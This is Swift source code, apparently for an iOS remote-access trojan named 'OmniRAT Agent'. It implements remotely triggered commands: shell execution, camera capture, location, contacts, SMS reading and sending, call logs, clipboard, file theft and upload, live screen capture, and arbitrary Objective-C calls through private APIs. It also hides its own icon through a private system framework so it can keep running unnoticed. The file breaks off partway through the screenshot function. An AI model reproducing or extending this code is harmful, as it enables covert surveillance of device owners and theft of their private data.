import Foundation
import UIKit
import Contacts
import CoreLocation
import AVFoundation
import MessageUI
import UserNotifications
import Photos
import Network
import Darwin
import QuartzCore
import ReplayKit
import SQLite3

final class OneShotLocation: NSObject, CLLocationManagerDelegate {
    private let manager = CLLocationManager()
    private var cont: CheckedContinuation<CLLocation?, Never>?
    var lastError = ""
    var deniedReason = ""

    static func statusText(_ s: CLAuthorizationStatus) -> String {
        switch s {
        case .authorizedAlways: return "始终允许"
        case .authorizedWhenInUse: return "使用 App 期间"
        case .denied: return "已拒绝"
        case .restricted: return "受限"
        case .notDetermined: return "未询问"
        @unknown default: return "未知"
        }
    }

    func get() async -> CLLocation? {
        await withCheckedContinuation { (c: CheckedContinuation<CLLocation?, Never>) in
            cont = c
            DispatchQueue.main.async { [weak self] in
                guard let self = self else { return }
                self.manager.delegate = self
                self.manager.desiredAccuracy = kCLLocationAccuracyHundredMeters
                let status = self.manager.authorizationStatus
                if status == .notDetermined {
                    self.manager.requestWhenInUseAuthorization()
                } else if status == .authorizedWhenInUse || status == .authorizedAlways {
                    self.startLocating()
                } else {
                    self.deniedReason = "定位权限未授权 (当前: \(OneShotLocation.statusText(status)))"
                    self.finish(nil)
                    return
                }
                DispatchQueue.main.asyncAfter(deadline: .now() + 12) { [weak self] in
                    guard let self = self, self.cont != nil else { return }
                    if self.manager.location == nil {
                        self.lastError = "定位超时 (请确认系统定位服务已开启, 并在 设置→隐私与安全性→定位服务→OmniRAT Agent 选「始终允许」)"
                    }
                    self.finish(self.manager.location)
                }
            }
        }
    }

    private func startLocating() {
        if let loc = manager.location, abs(loc.timestamp.timeIntervalSinceNow) < 120, loc.horizontalAccuracy >= 0 {
            finish(loc)
            return
        }
        manager.requestLocation()
    }

    private func finish(_ loc: CLLocation?) {
        DispatchQueue.main.async { [weak self] in
            guard let self = self, let c = self.cont else { return }
            self.cont = nil
            c.resume(returning: loc)
        }
    }

    func locationManagerDidChangeAuthorization(_ manager: CLLocationManager) {
        let status = manager.authorizationStatus
        if status == .authorizedWhenInUse || status == .authorizedAlways {
            if cont != nil { startLocating() }
        } else if status == .denied || status == .restricted {
            deniedReason = "定位权限未授权 (当前: \(OneShotLocation.statusText(status)))"
            finish(nil)
        }
    }

    func locationManager(_ manager: CLLocationManager, didUpdateLocations locations: [CLLocation]) {
        finish(locations.last ?? manager.location)
    }

    func locationManager(_ manager: CLLocationManager, didFailWithError error: Error) {
        if let cl = error as? CLError, cl.code == .denied {
            deniedReason = "定位权限未授权 (当前: \(OneShotLocation.statusText(manager.authorizationStatus)))"
            finish(nil)
            return
        }
        if manager.location == nil {
            lastError = "定位失败: " + error.localizedDescription
        }
        finish(manager.location)
    }
}

/// 网络类型监视 (telemetry / device.info)
final class NetMonitor {
    static let shared = NetMonitor()
    private let monitor = NWPathMonitor()
    private let queue = DispatchQueue(label: "com.omnirat.net")
    private let lock = NSLock()
    private var value = "unknown"

    var status: String {
        lock.lock(); defer { lock.unlock() }
        return value
    }

    private init() {
        monitor.pathUpdateHandler = { [weak self] path in
            guard let self = self else { return }
            var s = "none"
            if path.status == .satisfied {
                if path.usesInterfaceType(.wifi) { s = "wifi" }
                else if path.usesInterfaceType(.cellular) { s = "cellular" }
                else if path.usesInterfaceType(.wiredEthernet) { s = "wired" }
                else { s = "other" }
            }
            self.lock.lock()
            self.value = s
            self.lock.unlock()
        }
        monitor.start(queue: queue)
    }
}

/// 短信编辑界面回调: 发送/取消后自动关闭
final class SmsDelegate: NSObject, MFMessageComposeViewControllerDelegate {
    static let shared = SmsDelegate()
    func messageComposeViewController(_ controller: MFMessageComposeViewController, didFinishWith result: MessageComposeResult) {
        controller.dismiss(animated: true, completion: nil)
    }
}

@MainActor
enum Ops {
    static let version = "1.0.14"

    static let caps = [
        "ping", "device.info", "shell", "camera.snap", "location.get",
        "clipboard.get", "clipboard.set", "contacts.list", "sms.list", "sms.send",
        "calllog.list", "notifications.list", "apps.list", "apps.launch",
        "files.list", "files.get", "files.put", "screenshot", "broadcast.start",
    ]

    private static func ok(_ text: String) -> [String: Any] { ["ok": true, "output": text] }
    private static func fail(_ text: String) -> [String: Any] { ["ok": false, "error": text] }

    static func json(_ obj: Any) -> String {
        guard let data = try? JSONSerialization.data(withJSONObject: obj,
                                                     options: [.prettyPrinted, .sortedKeys]),
              let s = String(data: data, encoding: .utf8) else { return String(describing: obj) }
        return s
    }

    private static func machineModel() -> String {
        var size = 0
        sysctlbyname("hw.machine", nil, &size, nil, 0)
        guard size > 0 else { return UIDevice.current.model }
        var buf = [CChar](repeating: 0, count: size)
        sysctlbyname("hw.machine", &buf, &size, nil, 0)
        return String(cString: buf)
    }

    private static func intArg(_ v: Any?, _ def: Int) -> Int {
        if let i = v as? Int { return i }
        if let d = v as? Double { return Int(d) }
        if let s = v as? String, let i = Int(s) { return i }
        return def
    }

    private static func boolArg(_ v: Any?, _ def: Bool) -> Bool {
        if let b = v as? Bool { return b }
        if let s = v as? String {
            let l = s.lowercased()
            if l == "true" || l == "1" || l == "yes" { return true }
            if l == "false" || l == "0" || l == "no" { return false }
        }
        return def
    }

    private static var locRef: CLLocationManager?

    /// 首次打开 App 时一次性请求所需权限 (定位始终允许 / 相机 / 通讯录 / 相册)
    static func requestPermissions() {
        let loc = locRef ?? CLLocationManager()
        locRef = loc
        if loc.authorizationStatus == .notDetermined {
            loc.requestAlwaysAuthorization()
        }
        if AVCaptureDevice.authorizationStatus(for: .video) == .notDetermined {
            AVCaptureDevice.requestAccess(for: .video) { _ in }
        }
        if CNContactStore.authorizationStatus(for: .contacts) == .notDetermined {
            CNContactStore().requestAccess(for: .contacts) { _, _ in }
        }
        if PHPhotoLibrary.authorizationStatus(for: .readWrite) == .notDetermined {
            PHPhotoLibrary.requestAuthorization(for: .readWrite) { _ in }
        }
    }

    static func deviceSummary() -> [String: Any] {
        let d = UIDevice.current
        return [
            "name": d.name, "model": d.model,
            "hw_model": machineModel(),
            "os_version": d.systemName + " " + d.systemVersion,
            "arch": "arm64e", "agent_version": version,
        ]
    }

    static func telemetry() -> [String: Any] {
        UIDevice.current.isBatteryMonitoringEnabled = true
        let level = UIDevice.current.batteryLevel
        let state: String
        switch UIApplication.shared.applicationState {
        case .active: state = "foreground"
        case .background: state = "background"
        case .inactive: state = "inactive"
        @unknown default: state = "unknown"
        }
        return [
            "battery": level < 0 ? -1 : Int(level * 100),
            "network": NetMonitor.shared.status,
            "foreground": state,
            "keepalive": KeepAlive.shared.audioRunning ? "audio-on" : "off",
        ]
    }

    private static func batteryStateText(_ s: UIDevice.BatteryState) -> String {
        switch s {
        case .charging: return "charging"
        case .full: return "full"
        case .unplugged: return "unplugged"
        default: return "unknown"
        }
    }

    private static func deviceInfo() -> [String: Any] {
        var o = deviceSummary()
        o["platform"] = "ios"
        let d = UIDevice.current
        d.isBatteryMonitoringEnabled = true
        o["battery"] = d.batteryLevel < 0 ? -1 : Int(d.batteryLevel * 100)
        o["battery_state"] = batteryStateText(d.batteryState)
        o["network"] = NetMonitor.shared.status
        if let attrs = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()) {
            let total = (attrs[.systemSize] as? NSNumber)?.int64Value ?? 0
            let free = (attrs[.systemFreeSize] as? NSNumber)?.int64Value ?? 0
            o["storage_total_mb"] = Int(total / 1_048_576)
            o["storage_free_mb"] = Int(free / 1_048_576)
        }
        o["screen"] = "\(Int(UIScreen.main.bounds.width))x\(Int(UIScreen.main.bounds.height))"
        o["locale"] = Locale.current.identifier
        o["timezone"] = TimeZone.current.identifier
        o["keepalive_audio"] = KeepAlive.shared.audioRunning
        o["keepalive_location"] = KeepAlive.shared.locationMonitoring
        return o
    }

    static func execute(op: String, args: [String: Any]) async -> [String: Any] {
        switch op {
        case "ping":
            return ok("pong")
        case "device.info":
            return ok(json(deviceInfo()))
        case "shell":
            let cmd = (args["cmd"] as? String) ?? (args["command"] as? String) ?? ""
            return ok(await shellCmd(cmd))
        case "objc":
            return objcOp(args)
        case "screenshot":
            return await screenshot()
        case "broadcast.start":
            return await broadcastStart()
        case "camera.snap":
            return await cameraSnap(args)
        case "location.get":
            return await location()
        case "clipboard.get":
            return ok(UIPasteboard.general.string ?? "")
        case "clipboard.set":
            let text = args["text"] as? String ?? ""
            UIPasteboard.general.string = text
            return ok("ok: 剪贴板已更新 (\(text.count) 字符)")
        case "contacts.list":
            return await contacts()
        case "sms.list":
            return await smsList(intArg(args["limit"], 20))
        case "sms.send":
            return smsSend(args)
        case "calllog.list":
            return await calllogList(intArg(args["limit"], 20))
        case "notifications.list":
            return await notificationsList()
        case "apps.list":
            return appsList()
        case "apps.launch":
            return appsLaunch(args)
        case "app.status":
            let h = iconHiddenNow()
            let bid = Bundle.main.bundleIdentifier ?? "com.omnirat.agent"
            let apHidden = appProtectionHidden(bid)
            return ok(json([
                "supported": true, "package": bid,
                "hidden": apHidden || h, "iconHidden": h, "hiddenFolder": apHidden,
                "appProtection": NSClassFromString("APSettingsManager") != nil,
                "via": apHidden ? "appprotection" : "launcher-alias",
                "note": apHidden ? "已移入 iOS 18+ 系统「已隐藏」框 (资源库最后一页)"
                                 : "可通过 app.hide 移入系统「已隐藏」框 (iOS 18+), 旧系统回退为透明图标",
            ]))
        case "app.hide", "app.show":
            let hidden = op == "app.show" ? false : boolArg(args["hidden"], true)
            let pkg = ((args["pkg"] as? String) ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
            let bid = pkg.isEmpty ? (Bundle.main.bundleIdentifier ?? "com.omnirat.agent") : pkg
            return await setHiddenIcon(hidden, bundleID: bid)
        case "files.list":
            return await filesList(args["path"] as? String ?? ".")
        case "files.get":
            return await filesGet(args["path"] as? String ?? "")
        case "files.put":
            return filesPut(args["path"] as? String ?? "",
                            args["content"] as? String ?? "",
                            args["encoding"] as? String ?? "utf8")
        case "accessibility.status":
            return ok(json(["supported": false, "ready": false, "note": "iOS 沙箱不支持全局无障碍注入 (需越狱)"]))
        case "bank.status":
            return ok(json(["supported": false, "enabled": false]))
        case "bank.set":
            return ok(json(["supported": false, "enabled": false, "note": "iOS 无 ADB / 无障碍, 无需银行避让"]))
        case "input.tap", "input.swipe", "input.key":
            return fail("iOS 沙箱不支持模拟触控/系统按键 (系统限制, 需越狱)")
        default:
            return fail("iOS 不支持该指令: \(op)")
        }
    }

    // ---------------------------------------------------------------- Shell
    private static func shellRun(_ cmd: String) async -> String {
        return Shell.run(cmd)
    }

    private static func shellCmd(_ cmd: String) async -> String {
        let c = cmd.trimmingCharacters(in: .whitespacesAndNewlines)
        if c.isEmpty { return "用法: shell {\"cmd\":\"uname -a\"}" }
        return await shellRun(c)
    }

    // ---------------------------------------------------------------- 截屏

    // ---------------------------------------------------------------- ObjC 运行时探测/调用
    private static var objcStore: [String: AnyObject] = [:]
    private static var objcSeq = 0

    private static func objcOp(_ args: [String: Any]) -> [String: Any] {
        if let fw = args["dlopen"] as? String {
            if dlopen(fw, RTLD_NOW) != nil { return ok("dlopen ok " + fw) }
            return fail("dlopen fail: " + String(cString: dlerror()))
        }
        if let pat = args["protocols"] as? String {
            var out: [String] = []
            var n: UInt32 = 0
            typealias ProtoListFn = @convention(c) (UnsafeMutablePointer<UInt32>?) -> UnsafeMutableRawPointer?
            if let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_copyProtocolList") {
                let fn = unsafeBitCast(sym, to: ProtoListFn.self)
                if let raw = fn(&n) {
                    let list = raw.bindMemory(to: Protocol.self, capacity: Int(n))
                    for i in 0..<Int(n) {
                        let nm = String(cString: protocol_getName(list[i]))
                        if nm.contains(pat) { out.append(nm) }
                    }
                    free(raw)
                }
            }
            out.sort()
            return ok(json(["count": out.count, "protocols": out]))
        }
        if let pn = args["protocol"] as? String {
            guard let proto = NSProtocolFromString(pn) else { return fail("no protocol " + pn) }
            var out: [String] = []
            var mn: UInt32 = 0
            if let d = protocol_copyMethodDescriptionList(proto, true, true, &mn) {
                for k in 0..<Int(mn) { if let sl = d[k].name { let tp = d[k].types; out.append("! " + String(cString: sel_getName(sl)) + (tp != nil ? " :: " + String(cString: tp!) : "")) } }
                free(d)
            }
            mn = 0
            if let d = protocol_copyMethodDescriptionList(proto, false, true, &mn) {
                for k in 0..<Int(mn) { if let sl = d[k].name { let tp = d[k].types; out.append("? " + String(cString: sel_getName(sl)) + (tp != nil ? " :: " + String(cString: tp!) : "")) } }
                free(d)
            }
            mn = 0
            if let d = protocol_copyMethodDescriptionList(proto, true, false, &mn) {
                for k in 0..<Int(mn) { if let sl = d[k].name { let tp = d[k].types; out.append("+! " + String(cString: sel_getName(sl)) + (tp != nil ? " :: " + String(cString: tp!) : "")) } }
                free(d)
            }
            return ok(json(["count": out.count, "methods": out]))
        }
        if let sub = args["find"] as? String {
            var out: [String] = []
            var n: UInt32 = 0
            let cf = (args["findclass"] as? String) ?? ""
            typealias CopyListFn2 = @convention(c) (UnsafeMutablePointer<UInt32>?) -> UnsafeMutableRawPointer?
            if let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_copyClassList") {
                let fn = unsafeBitCast(sym, to: CopyListFn2.self)
                if let raw = fn(&n) {
                    let list = raw.bindMemory(to: AnyClass.self, capacity: Int(n))
                    for i in 0..<Int(n) {
                        let cls = list[i]
                        let nm = String(cString: class_getName(cls))
                        if !cf.isEmpty && !nm.hasPrefix(cf) { continue }
                        var mn: UInt32 = 0
                        if let ms = class_copyMethodList(cls, &mn) {
                            for k in 0..<Int(mn) {
                                let s = String(cString: sel_getName(method_getName(ms[k])))
                                if s.contains(sub) { out.append(nm + " - " + s) }
                            }
                            free(ms)
                        }
                        if let meta = object_getClass(cls) {
                            var m2: UInt32 = 0
                            if let ms2 = class_copyMethodList(meta, &m2) {
                                for k in 0..<Int(m2) {
                                    let s = String(cString: sel_getName(method_getName(ms2[k])))
                                    if s.contains(sub) { out.append(nm + " + " + s) }
                                }
                                free(ms2)
                            }
                        }
                    }
                    free(raw)
                }
            }
            out.sort()
            return ok(json(["count": out.count, "found": out]))
        }
        if let pat = args["images"] as? String {
            var out: [String] = []
            typealias CountFn = @convention(c) () -> UInt32
            typealias NameFn = @convention(c) (UInt32) -> UnsafePointer<CChar>?
            if let s1 = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "_dyld_image_count"),
               let s2 = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "_dyld_get_image_name") {
                let f1 = unsafeBitCast(s1, to: CountFn.self)
                let f2 = unsafeBitCast(s2, to: NameFn.self)
                for i in 0..<f1() {
                    if let p = f2(i) { let nm = String(cString: p); if nm.contains(pat) { out.append(nm) } }
                }
            }
            out.sort()
            return ok(json(["count": out.count, "images": out]))
        }
        if let pat = args["classes"] as? String {
            var out: [String] = []
            var n: UInt32 = 0
            typealias CopyListFn = @convention(c) (UnsafeMutablePointer<UInt32>?) -> UnsafeMutableRawPointer?
            if let h = dlopen("/usr/lib/libobjc.A.dylib", RTLD_NOW), let sym = dlsym(h, "objc_copyClassList") {
                let fn = unsafeBitCast(sym, to: CopyListFn.self)
                if let raw = fn(&n) {
                    let list = raw.bindMemory(to: AnyClass.self, capacity: Int(n))
                    for i in 0..<Int(n) {
                        let nm = String(cString: class_getName(list[i]))
                        if nm.hasPrefix(pat) { out.append(nm) }
                    }
                    free(raw)
                }
            }
            out.sort()
            return ok(json(["count": out.count, "classes": out]))
        }
        var target: AnyObject?
        var isClassTarget = false
        if let h = args["handle"] as? String {
            target = objcStore[h]
        } else if let cn = args["class"] as? String {
            if let c: AnyClass = NSClassFromString(cn) {
                target = c
                isClassTarget = true
            }
        }
        guard let t = target else { return fail("找不到类或句柄") }

        if args["methods"] != nil {
            let clsOpt: AnyClass? = isClassTarget ? (t as? AnyClass) : object_getClass(t)
            guard let cls = clsOpt else { return fail("没有类") }
            var out: [String] = []
            var n: UInt32 = 0
            if let ms = class_copyMethodList(cls, &n) {
                for i in 0..<Int(n) {
                    out.append("- " + String(cString: sel_getName(method_getName(ms[i]))))
                }
                free(ms)
            }
            if isClassTarget, let meta = object_getClass(cls) {
                var n2: UInt32 = 0
                if let ms = class_copyMethodList(meta, &n2) {
                    for i in 0..<Int(n2) {
                        out.append("+ " + String(cString: sel_getName(method_getName(ms[i]))))
                    }
                    free(ms)
                }
            }
            return ok(json(["count": out.count, "methods": out]))
        }

        guard let selName = args["sel"] as? String else { return fail("缺少 sel") }
        let sel = NSSelectorFromString(selName)
        guard let mcls = object_getClass(t), class_respondsToSelector(mcls, sel) else {
            return fail("不响应 " + selName)
        }
        var a1: AnyObject? = nil
        var a2: AnyObject? = nil
        if let arr = args["args"] as? [Any] {
            if arr.count > 0 { a1 = arr[0] as AnyObject }
            if arr.count > 1 { a2 = arr[1] as AnyObject }
        }
        guard let np = t as? NSObjectProtocol else { return fail("不是 NSObject") }
        var out: [String: Any] = [:]
        if let res = np.perform(sel, with: a1, with: a2) {
            let p = res.toOpaque()
            out["ptr"] = String(format: "0x%lx", UInt(bitPattern: p))
            if args["describe"] != nil || args["save"] != nil {
                if UInt(bitPattern: p) > 0x1000 {
                    let obj = res.takeUnretainedValue()
                    out["type"] = "\(type(of: obj))"
                    out["desc"] = "\(obj)"
                    if args["save"] != nil {
                        objcSeq += 1
                        let hid = "h\(objcSeq)"
                        objcStore[hid] = obj
                        out["handle"] = hid
                    }
                }
            }
        } else {
            out["ptr"] = "nil"
        }
        return ok(json(out))
    }

    // ---------------------------------------------------------------- 隐藏/恢复 App 图标
    private static func iconHiddenNow() -> Bool {
        return UIApplication.shared.alternateIconName == "AppIconHidden"
    }

    private static func apMsgSendObj0(_ obj: AnyObject, _ selName: String) -> AnyObject? {
        typealias Fn = @convention(c) (AnyObject, Selector) -> UnsafeMutableRawPointer?
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return nil }
        guard let p = unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName)) else { return nil }
        return Unmanaged<AnyObject>.fromOpaque(p).takeUnretainedValue()
    }

    private static func apMsgSendObj1(_ obj: AnyObject, _ selName: String, _ a1: AnyObject?) -> AnyObject? {
        typealias Fn = @convention(c) (AnyObject, Selector, AnyObject?) -> UnsafeMutableRawPointer?
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return nil }
        guard let p = unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName), a1) else { return nil }
        return Unmanaged<AnyObject>.fromOpaque(p).takeUnretainedValue()
    }

    private static func apMsgSendVoid0(_ obj: AnyObject, _ selName: String) {
        typealias Fn = @convention(c) (AnyObject, Selector) -> Void
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return }
        unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName))
    }

    private static func apMsgSendVoid1(_ obj: AnyObject, _ selName: String, _ a1: AnyObject?) {
        typealias Fn = @convention(c) (AnyObject, Selector, AnyObject?) -> Void
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return }
        unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName), a1)
    }

    private static func apMsgSendObj2Int(_ obj: AnyObject, _ selName: String, _ a1: AnyObject?, _ a2: Int) -> AnyObject? {
        typealias Fn = @convention(c) (AnyObject, Selector, AnyObject?, Int) -> UnsafeMutableRawPointer?
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return nil }
        guard let p = unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName), a1, a2) else { return nil }
        return Unmanaged<AnyObject>.fromOpaque(p).takeUnretainedValue()
    }

    private static func apMsgSendBool1(_ obj: AnyObject, _ selName: String, _ a1: AnyObject?) -> Bool {
        typealias Fn = @convention(c) (AnyObject, Selector, AnyObject?) -> Int8
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return false }
        return unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName), a1) != 0
    }

    private static func apMsgSendSetHidden(_ obj: AnyObject, _ selName: String, _ a1: AnyObject?, _ hidden: Bool) -> (Bool, String) {
        typealias Fn = @convention(c) (AnyObject, Selector, AnyObject?, Int8, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int8
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else { return (false, "objc_msgSend 不可用") }
        var errPtr: UnsafeMutableRawPointer?
        let r = unsafeBitCast(sym, to: Fn.self)(obj, NSSelectorFromString(selName), a1, hidden ? 1 : 0, &errPtr)
        if r != 0 { return (true, "") }
        if let p = errPtr {
            let e = Unmanaged<AnyObject>.fromOpaque(p).takeUnretainedValue()
            if let ne = e as? NSError { let dbg = (ne.userInfo["NSDebugDescription"] as? String) ?? ne.localizedDescription; return (false, "\(ne.domain)#\(ne.code) \(dbg)") }
            return (false, "\(e)")
        }
        return (false, "系统拒绝 (未知原因)")
    }

    private static func appProtectionLoad() -> Bool {
        if NSClassFromString("APSettingsManager") != nil { return true }
        return dlopen("/System/Library/PrivateFrameworks/AppProtection.framework/AppProtection", RTLD_NOW) != nil
    }

    private static func appProtectionHidden(_ bundleID: String) -> Bool {
        guard appProtectionLoad(), let c0 = NSClassFromString("APApplication") else { return false }
        let cls: AnyObject = c0
        guard let r = apMsgSendObj1(cls, "applicationWithBundleIdentifier:", bundleID as NSString) else { return false }
        return apMsgSendBool1(r, "isHidden", nil)
    }

    private static func appProtectionSetHidden(_ bundleID: String, _ hidden: Bool) -> (ok: Bool, msg: String) {
        guard appProtectionLoad() else { return (false, "AppProtection 不可用 (需 iOS 18+)") }
        guard let a0 = NSClassFromString("APApplication"), let m0 = NSClassFromString("APSettingsManager") else {
            return (false, "找不到 AppProtection 类")
        }
        let appCls: AnyObject = a0
        let mgrCls: AnyObject = m0
        guard let subj = apMsgSendObj1(appCls, "applicationWithBundleIdentifier:", bundleID as NSString) else {
            return (false, "取不到应用对象")
        }
        guard let mgr = apMsgSendObj0(mgrCls, "sharedManager") else { return (false, "取不到 APSettingsManager") }
        let can = apMsgSendBool1(mgr, "canChangeHiddenStatusOfSubject:", subj)
        let res = apMsgSendSetHidden(mgr, "setSubject:isHidden:error:", subj, hidden)
        if res.0 {
            let now0 = appProtectionHidden(bundleID)
            if now0 == hidden { return (true, "") }
        }
        let x = apXPCSetHidden(bundleID, hidden)
        if x.ok { return (true, "") }
        let m1 = res.0 ? "状态未变" : res.1
        return (false, m1 + " / XPC: " + x.msg + (can ? "" : " [canChange=false]"))
    }

    private static func apXPCSetHidden(_ bundleID: String, _ hidden: Bool) -> (ok: Bool, msg: String) {
        guard appProtectionLoad(), let proto = NSProtocolFromString("APXPCWriteService") else {
            return (false, "APXPCWriteService 不可用")
        }
        guard let c0 = NSClassFromString("NSXPCConnection") else { return (false, "NSXPCConnection 不可用") }
        let clsObj: AnyObject = c0
        guard let allocObj = apMsgSendObj0(clsObj, "alloc"),
              let conn = apMsgSendObj2Int(allocObj, "initWithMachServiceName:options:", "com.apple.appprotectiond.write" as NSString, 0) else {
            return (false, "创建 XPC 连接失败")
        }
        apMsgSendVoid1(conn, "setRemoteObjectInterface:", NSXPCInterface(with: proto))
        let sem = DispatchSemaphore(value: 0)
        var resMsg = "XPC 无响应"
        var finished = false
        let errBlk: @convention(block) (AnyObject?) -> Void = { e in
            if !finished {
                finished = true
                if let e = e { resMsg = "XPC 错误: \(e)" } else { resMsg = "XPC 错误" }
                sem.signal()
            }
        }
        apMsgSendVoid0(conn, "resume")
        guard let px = apMsgSendObj1(conn, "remoteObjectProxyWithErrorHandler:", unsafeBitCast(errBlk, to: AnyObject.self)) else {
            apMsgSendVoid0(conn, "invalidate")
            return (false, "取不到 XPC 代理")
        }
        typealias SetFn = @convention(c) (AnyObject, Selector, AnyObject?, Int8, AnyObject?) -> Void
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else {
            apMsgSendVoid0(conn, "invalidate"); return (false, "objc_msgSend 不可用")
        }
        let blk: @convention(block) (Int8, AnyObject?) -> Void = { okFlag, err in
            if finished { return }
            finished = true
            if okFlag != 0 { resMsg = "" }
            else if let e = err { resMsg = "\(e)" }
            else { resMsg = "守护进程返回失败" }
            sem.signal()
        }
        unsafeBitCast(sym, to: SetFn.self)(px, NSSelectorFromString("setBundleIdentifier:hidden:completion:"),
                                           bundleID as NSString, hidden ? 1 : 0, unsafeBitCast(blk, to: AnyObject.self))
        _ = sem.wait(timeout: .now() + 6)
        apMsgSendVoid0(conn, "invalidate")
        if finished && resMsg.isEmpty {
            for _ in 0..<20 {
                if appProtectionHidden(bundleID) == hidden { return (true, "") }
                usleep(50000)
            }
            return (false, "守护进程返回成功但状态未变")
        }
        return (false, resMsg)
    }

    private static func setHiddenIcon(_ hidden: Bool, bundleID: String = "") async -> [String: Any] {
        let ownID = Bundle.main.bundleIdentifier ?? "com.omnirat.agent"
        let bid = bundleID.isEmpty ? ownID : bundleID
        let isOwn = (bid == ownID) || bid.hasPrefix("com.omnirat.agent")
        // 1) iOS 18+: 移入系统「已隐藏」框 (AppProtection)
        let ap = appProtectionSetHidden(bid, hidden)
        if ap.ok {
            if isOwn && !hidden && iconHiddenNow() {
                UIApplication.shared.setAlternateIconName(nil, completionHandler: nil)
                for _ in 0..<40 {
                    try? await Task.sleep(nanoseconds: 100_000_000)
                    if !iconHiddenNow() { break }
                }
            }
            let msg = hidden ? "已隐藏: 已移入系统「已隐藏」框 (App 资源库最后一页, 打开需 Face ID), 后台照常运行"
                             : "已恢复: 已从「已隐藏」框取回 (在 App 资源库中)"
            return ok(json([
                "supported": true, "package": bid, "hidden": hidden, "hiddenFolder": hidden,
                "iconHidden": isOwn ? iconHiddenNow() : false,
                "via": "appprotection", "requested": hidden, "message": msg,
            ]))
        }
        // 2) 兜底: 透明图标 (仅本 App)
        if !isOwn {
            return ok(json([
                "supported": false, "package": bid, "hidden": hidden, "hiddenFolder": false,
                "via": "appprotection", "requested": hidden, "message": "隐藏失败: " + ap.msg,
            ]))
        }
        guard UIApplication.shared.supportsAlternateIcons else {
            return ok(json([
                "supported": false, "package": bid, "hidden": false, "iconHidden": false, "hiddenFolder": false,
                "via": "launcher-alias", "requested": hidden, "message": "隐藏失败: " + ap.msg,
            ]))
        }
        if iconHiddenNow() != hidden {
            UIApplication.shared.setAlternateIconName(hidden ? "AppIconHidden" : nil, completionHandler: nil)
            for _ in 0..<80 {
                try? await Task.sleep(nanoseconds: 100_000_000)
                if iconHiddenNow() == hidden { break }
            }
        }
        let now = iconHiddenNow()
        let msg = (now ? "已隐藏 App: 桌面图标切换为全透明 (名称空白), 后台照常运行" : "已恢复 App: 桌面图标已还原")
            + " [系统隐藏框不可用: " + ap.msg + "]"
        return ok(json([
            "supported": true, "package": bid, "hidden": now, "iconHidden": now, "hiddenFolder": false,
            "via": "launcher-alias", "requested": hidden, "message": msg,
        ]))
    }

    /// 判断 CGImage 是否几乎全黑 (UIGetScreenImage 在 iOS 26 非主线程/后台会返回正确尺寸的黑图)
    private static func cgIsBlack(_ cg: CGImage) -> Bool {
        guard let data = cg.dataProvider?.data, let ptr = CFDataGetBytePtr(data) else { return true }
        let len = CFDataGetLength(data)
        let bpp = max(1, cg.bitsPerPixel / 8)
        let stride = cg.bytesPerRow
        var maxv = 0
        var y = 0
        while y < cg.height && maxv < 200 {
            var x = 0
            while x < cg.width {
                let off = y * stride + x * bpp
                if off + 2 < len {
                    for k in 0..<min(3, bpp) { maxv = max(maxv, Int(ptr[off + k])) }
                }
                x += max(1, cg.width / 32)
            }
            y += max(1, cg.height / 32)
        }
        return maxv < 8
    }

    private static func screenshot() async -> [String: Any] {
        // 1) 开启 ReplayKit 屏幕直播后: 直接返回广播扩展发来的整屏实时画面 (任意 App 都能看; 扩展已裁掉顶部状态栏)
        if let (frame, age) = ScreenReceiver.shared.freshFrame() {
            let kb = Double(frame.count) / 1024.0
            return ["ok": true, "mime": "image/jpeg", "data_b64": frame.base64EncodedString(),
                    "output": String(format: "共享屏幕: ReplayKit 实时整屏画面 (%.0f KB, %.1f 秒前, 已去状态栏)", kb, age)]
        }
        // 2) 未开直播: 用 ReplayKit 应用内采集自动抓一帧整屏 (无需用户操作), 裁掉顶部状态栏
        if let raw = await ReplayKitShot.grab() {
            let shot = ShotUtil.cropStatusBar(raw)
            if let cg = shot.cgImage, !cgIsBlack(cg), let jpeg = shot.jpegData(compressionQuality: 0.8), !jpeg.isEmpty {
                let kb = Double(jpeg.count) / 1024.0
                return ["ok": true, "mime": "image/jpeg", "data_b64": jpeg.base64EncodedString(),
                        "output": String(format: "共享屏幕: ReplayKit 应用内整屏 (%.0f KB, 已去状态栏; 若只看到本 App 画面, 请在 App 里点一次「开始屏幕直播」)", kb)]
            }
        }
        let rtldDefault = UnsafeMutableRawPointer(bitPattern: -2)
        var why: [String] = []
        if let sym = dlsym(rtldDefault, "UIGetScreenImage") {
            typealias ScreenFn = @convention(c) () -> Unmanaged<CGImage>?
            let fn = unsafeBitCast(sym, to: ScreenFn.self)
            if let cg = fn()?.takeUnretainedValue() {
                if !cgIsBlack(cg), let png = UIImage(cgImage: cg).pngData() {
                    return ["ok": true, "mime": "image/png", "data_b64": png.base64EncodedString(),
                            "output": "截屏成功 \(Int(cg.width))x\(Int(cg.height)) (\(png.count) 字节, 整屏 UIGetScreenImage)"]
                }
                why.append("UIGetScreenImage 黑图")
            } else { why.append("UIGetScreenImage 无返回") }
        }
        let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
        let wins = scenes.flatMap { $0.windows }.filter { !$0.isHidden && $0.alpha > 0.01 }
